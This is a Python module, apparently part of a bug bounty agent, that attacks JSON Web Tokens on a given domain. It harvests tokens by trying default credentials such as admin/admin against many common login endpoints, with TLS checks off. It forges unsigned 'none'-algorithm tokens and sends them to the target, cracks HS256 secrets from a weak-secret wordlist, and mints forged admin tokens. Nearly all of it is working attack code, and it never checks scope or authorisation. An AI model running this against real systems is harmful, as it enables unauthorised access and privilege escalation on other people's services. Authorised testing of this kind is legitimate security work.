"""
Bug Bounty Agent - JWT Attack Module
Crack, forge, and manipulate JSON Web Tokens.
Turn user tokens into admin tokens. The keys to the kingdom.
"""

import os as _os, sys as _sys
_os.environ.setdefault("PYTHONUTF8", "1")
if _sys.platform == "win32":
    try:
        _sys.stdout.reconfigure(encoding="utf-8", errors="replace")
        _sys.stderr.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass


import asyncio
import base64
import hashlib
import hmac
import json
import logging
import re
import urllib.parse
from typing import Optional

import httpx

from config import REQUEST_TIMEOUT, MAX_CONCURRENT

logger = logging.getLogger(__name__)


# Common weak JWT secrets (top 100 from jwt-cracker wordlists)
WEAK_SECRETS = [
    "secret", "password", "123456", "admin", "key", "test",
    "jwt_secret", "supersecret", "changeme", "default",
    "s3cr3t", "mysecret", "token", "auth", "private",
    "public", "qwerty", "abc123", "letmein", "welcome",
    "monkey", "dragon", "master", "login", "passw0rd",
    "iloveyou", "trustno1", "sunshine", "princess", "football",
    "shadow", "michael", "12345678", "1234567890", "000000",
    "access", "hello", "charlie", "donald", "password1",
    "1234", "12345", "123456789", "654321", "superman",
    "batman", "root", "toor", "pass", "god",
    "your-256-bit-secret", "secret-key", "jwt-secret",
    "HS256-secret", "my-secret-key", "application-secret",
    "development", "production", "staging", "api-key",
    "shhhhh", "keyboard-cat", "genspark", "hackme",
]


def decode_jwt(token: str) -> dict:
    """Decode a JWT without verification."""
    try:
        parts = token.split(".")
        if len(parts) != 3:
            return None

        def _pad_b64(s):
            return s + "=" * (4 - len(s) % 4)

        header = json.loads(base64.urlsafe_b64decode(_pad_b64(parts[0])))
        payload = json.loads(base64.urlsafe_b64decode(_pad_b64(parts[1])))

        return {
            "header": header,
            "payload": payload,
            "signature": parts[2],
            "raw": token,
        }
    except Exception:
        return None


def sign_hs256(header_b64: str, payload_b64: str, secret: str) -> str:
    """Sign a JWT with HS256."""
    message = f"{header_b64}.{payload_b64}".encode()
    sig = hmac.new(secret.encode(), message, hashlib.sha256).digest()
    return base64.urlsafe_b64encode(sig).rstrip(b"=").decode()


def forge_jwt_none(payload: dict) -> str:
    """Create a JWT with algorithm 'none' (no signature)."""
    header = {"alg": "none", "typ": "JWT"}
    header_b64 = base64.urlsafe_b64encode(json.dumps(header).encode()).rstrip(b"=").decode()
    payload_b64 = base64.urlsafe_b64encode(json.dumps(payload).encode()).rstrip(b"=").decode()
    return f"{header_b64}.{payload_b64}."


def forge_jwt_hs256(payload: dict, secret: str) -> str:
    """Create a JWT with HS256 and a known secret."""
    header = {"alg": "HS256", "typ": "JWT"}
    header_b64 = base64.urlsafe_b64encode(json.dumps(header).encode()).rstrip(b"=").decode()
    payload_b64 = base64.urlsafe_b64encode(json.dumps(payload).encode()).rstrip(b"=").decode()
    sig = sign_hs256(header_b64, payload_b64, secret)
    return f"{header_b64}.{payload_b64}.{sig}"


def crack_hs256(token: str) -> Optional[str]:
    """Try to crack an HS256 JWT secret using common passwords."""
    parts = token.split(".")
    if len(parts) != 3:
        return None

    message = f"{parts[0]}.{parts[1]}".encode()
    target_sig = parts[2]

    # Add padding for comparison
    def _norm_sig(s):
        return s.rstrip("=")

    target_norm = _norm_sig(target_sig)

    for secret in WEAK_SECRETS:
        sig = hmac.new(secret.encode(), message, hashlib.sha256).digest()
        candidate = base64.urlsafe_b64encode(sig).decode().rstrip("=")
        if candidate == target_norm:
            return secret

    return None


async def find_jwts(domain: str, endpoints: list[str] = None) -> list[dict]:
    """Find JWTs in responses, cookies, headers, AND JSON login responses."""
    found_jwts = []
    seen_tokens = set()
    jwt_pattern = re.compile(r'eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+')

    base_url = f"https://{domain}"
    try:
        async with httpx.AsyncClient(verify=False) as c:
            await c.get(base_url, timeout=5)
    except Exception:
        base_url = f"http://{domain}"

    def _add_jwt(token_str, source):
        if token_str in seen_tokens:
            return
        decoded = decode_jwt(token_str)
        if decoded:
            seen_tokens.add(token_str)
            found_jwts.append({
                "token": token_str,
                "decoded": decoded,
                "source": source,
            })

    def _scan_response(resp, label):
        """Scan a response for JWTs in body, cookies, headers."""
        # Check response body (works for both HTML and JSON)
        for match in jwt_pattern.finditer(resp.content.decode('utf-8', errors='replace')):
            _add_jwt(match.group(), f"body:{label}")

        # Check cookies
        for cookie_header in resp.headers.get_list("set-cookie"):
            for match in jwt_pattern.finditer(cookie_header):
                _add_jwt(match.group(), f"cookie:{label}")

        # Check Authorization header in JS (hardcoded tokens)
        auth_pattern = re.compile(r'["\']Bearer\s+(eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+)["\']')
        for match in auth_pattern.finditer(resp.content.decode('utf-8', errors='replace')):
            _add_jwt(match.group(1), f"hardcoded_bearer:{label}")

    # Phase 1: Probe GET endpoints
    test_urls = [base_url]
    if endpoints:
        test_urls.extend(endpoints[:20])

    async with httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT) as client:
        for url in test_urls:
            try:
                resp = await client.get(url, follow_redirects=True)
                _scan_response(resp, url)
            except Exception:
                pass

        # Phase 2: Probe common login endpoints with test creds
        # This catches SPAs/APIs that return JWTs in JSON response bodies
        login_endpoints = [
            "/rest/user/login", "/api/login", "/api/v1/login", "/api/auth/login",
            "/auth/login", "/login", "/api/v1/auth", "/api/authenticate",
            "/api/v1/authenticate", "/api/token", "/api/v1/token",
            "/oauth/token", "/api/sessions", "/api/v1/sessions",
            "/users/login", "/user/login", "/api/users/login",
        ]

        # Common test credential combos
        cred_combos = [
            {"email": "admin@admin.com", "password": "admin123"},
            {"email": "test@test.com", "password": "test"},
            {"email": "admin@juice-sh.op", "password": "admin123"},
            {"username": "admin", "password": "admin"},
            {"username": "admin", "password": "password"},
            {"username": "test", "password": "test"},
            {"user": "admin", "pass": "admin"},
        ]

        for endpoint in login_endpoints:
            url = f"{base_url}{endpoint}"
            for creds in cred_combos:
                try:
                    # Try JSON body
                    resp = await client.post(
                        url,
                        json=creds,
                        follow_redirects=True,
                    )
                    _scan_response(resp, f"POST {url}")

                    # If we got a JWT, no need to try more creds on this endpoint
                    if any(jwt_pattern.search(resp.content.decode('utf-8', errors='replace')) for _ in [1]):
                        break

                    # Try form-encoded too
                    resp2 = await client.post(
                        url,
                        data=creds,
                        follow_redirects=True,
                    )
                    _scan_response(resp2, f"POST(form) {url}")
                    if any(jwt_pattern.search(resp2.text) for _ in [1]):
                        break

                except Exception:
                    pass

                # Don't hammer the server
                if found_jwts:
                    break

    return found_jwts


async def test_jwt_attacks(domain: str, jwts: list[dict]) -> dict:
    """
    Test JWT vulnerabilities:
    1. Algorithm 'none' bypass
    2. Weak secret cracking (HS256)
    3. Role escalation (change role to admin)
    4. Expiration bypass (extend exp)
    """
    results = {"findings": [], "tested": 0, "cracked_secrets": []}

    base_url = f"https://{domain}"
    try:
        async with httpx.AsyncClient(verify=False) as c:
            await c.get(base_url, timeout=5)
    except Exception:
        base_url = f"http://{domain}"

    async with httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT) as client:
        for jwt_info in jwts[:5]:
            token = jwt_info["token"]
            decoded = jwt_info["decoded"]
            header = decoded["header"]
            payload = decoded["payload"]
            source = jwt_info["source"]
            alg = header.get("alg", "unknown")

            results["tested"] += 1

            # Attack 1: Algorithm None
            if alg.startswith("HS") or alg.startswith("RS"):
                none_token = forge_jwt_none(payload)
                try:
                    # Try using the none-algorithm token
                    resp = await client.get(
                        base_url,
                        headers={"Authorization": f"Bearer {none_token}"},
                        follow_redirects=True,
                    )
                    results["tested"] += 1

                    if resp.status_code == 200 and "unauthorized" not in resp.content.decode('utf-8', errors='replace').lower() and "invalid" not in resp.content.decode('utf-8', errors='replace').lower():
                        results["findings"].append({
                            "type": "JWT Algorithm None Bypass",
                            "severity": "critical",
                            "location": base_url,
                            "evidence": f"Server accepts JWT with 'none' algorithm. Any token can be forged without knowing the secret.",
                            "payload": none_token[:80] + "...",
                            "remediation": "Reject JWTs with 'none' algorithm. Whitelist only HS256/RS256.",
                        })
                except Exception:
                    pass

            # Attack 2: Crack weak HS256 secret
            if alg == "HS256":
                cracked = crack_hs256(token)
                if cracked:
                    results["cracked_secrets"].append(cracked)

                    # Forge admin token
                    admin_payload = payload.copy()
                    for role_field in ["role", "admin", "is_admin", "user_type", "access_level", "permissions"]:
                        if role_field in admin_payload:
                            admin_payload[role_field] = "admin"

                    # Also try adding role if not present
                    if "role" not in admin_payload:
                        admin_payload["role"] = "admin"

                    admin_token = forge_jwt_hs256(admin_payload, cracked)

                    results["findings"].append({
                        "type": "JWT Weak Secret (Cracked)",
                        "severity": "critical",
                        "location": source,
                        "evidence": f"JWT secret cracked: '{cracked}'. Any token can be forged, including admin tokens. Algorithm: {alg}.",
                        "payload": f"Secret: {cracked} | Forged admin token: {admin_token[:60]}...",
                        "remediation": "Use a strong random secret (256+ bits). Never use dictionary words.",
                    })

            # Attack 3: Check for sensitive data in payload
            sensitive_fields = ["password", "pass", "secret", "ssn", "credit_card", "cc", "api_key", "private_key"]
            for field in sensitive_fields:
                if field in payload:
                    results["findings"].append({
                        "type": "Sensitive Data in JWT",
                        "severity": "high",
                        "location": source,
                        "evidence": f"JWT payload contains sensitive field '{field}'. JWTs are base64-encoded (not encrypted) -- anyone can read the contents.",
                        "payload": f"Field: {field}",
                        "remediation": "Never store sensitive data in JWT payloads. JWTs are not encrypted.",
                    })

            # Attack 4: Check expiration
            exp = payload.get("exp")
            if exp is None:
                results["findings"].append({
                    "type": "JWT Missing Expiration",
                    "severity": "medium",
                    "location": source,
                    "evidence": "JWT has no 'exp' (expiration) claim. Token never expires. If stolen, it's valid forever.",
                    "payload": token[:60] + "...",
                    "remediation": "Always set an expiration time (exp) on JWTs. Use short-lived tokens with refresh mechanism.",
                })

            # Attack 5: Algorithm confusion (HS256 vs RS256)
            if alg == "RS256":
                # If server uses RS256, try sending HS256 with public key as secret
                results["findings"].append({
                    "type": "JWT Algorithm Confusion Possible",
                    "severity": "info",
                    "location": source,
                    "evidence": f"JWT uses {alg}. If the public key is known, an attacker might try HS256 with the public key as the secret (algorithm confusion attack).",
                    "payload": "Needs public key to test",
                    "remediation": "Verify the algorithm matches expected. Never allow algorithm switching.",
                })

    return results


async def hunt_jwt_vulns(domain: str, endpoints: list[str] = None) -> dict:
    """Full JWT hunting pipeline."""
    # Step 1: Find JWTs
    jwts = await find_jwts(domain, endpoints)

    if not jwts:
        return {"findings": [], "tested": 0, "jwts_found": 0, "note": "No JWTs found"}

    # Step 2: Attack them
    results = await test_jwt_attacks(domain, jwts)
    results["jwts_found"] = len(jwts)

    return results
